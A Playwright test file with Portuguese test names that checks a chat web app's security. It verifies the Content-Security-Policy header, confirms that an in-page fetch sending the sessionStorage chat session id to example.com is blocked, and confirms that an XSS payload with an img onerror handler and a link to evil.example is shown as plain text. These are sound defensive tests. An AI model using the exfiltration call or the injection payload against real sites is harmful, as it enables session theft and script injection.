import { expect, test } from "./fixtures";

test("a política de conteúdo vale para a página inteira, sem nenhuma violação", async ({
  page,
  api,
  copy,
  home,
}) => {
  const violations: string[] = [];
  page.on("console", (message) => {
    if (message.type() === "error" && /Content Security Policy/i.test(message.text())) {
      violations.push(message.text());
    }
  });

  const response = await page.goto(home);
  const policy = response!.headers()["content-security-policy"];
  for (const directive of [
    "default-src 'self'",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "script-src-attr 'none'",
  ]) {
    expect(policy.split("; ")).toContain(directive);
  }
  expect(policy).not.toContain("unsafe-eval");

  await page.getByRole("button", { name: /Maria Helena Santos/ }).click();
  await page.getByRole("button", { name: copy.chips.consultar_limite.label }).first().click();
  await expect(page.getByRole("log")).toContainText(/R\$\s500/);
  await page.getByRole("banner").getByRole("link").nth(api.locale === "en" ? 0 : 1).click();
  await expect(page).not.toHaveURL(new RegExp(`${home}$`));
  expect(violations).toEqual([]);
});

test("nada que um script injetado mande sai da nossa origem", async ({ page, home }) => {
  await page.goto(home);
  const leaked = await page.evaluate(() =>
    fetch("https://example.com/?s=" + sessionStorage.getItem("chat_session_id")).then(
      () => true,
      () => false
    )
  );
  expect(leaked).toBe(false);
});

test("marcação dentro de uma resposta aparece como texto", async ({ page, api, copy, home }) => {
  const message = '<img src=x onerror="document.title=\'x\'"> <a href="//evil.example">link</a>';
  await api.reply("unified/chat", api.signedIn({ message }));
  await page.goto(home);
  const field = page.getByRole("textbox", { name: copy.composer.label });
  await field.fill("oi");
  await field.press("Enter");
  await expect(page.getByRole("log")).toContainText(message);
  await expect(page.getByRole("log").locator("img, a")).toHaveCount(0);
});
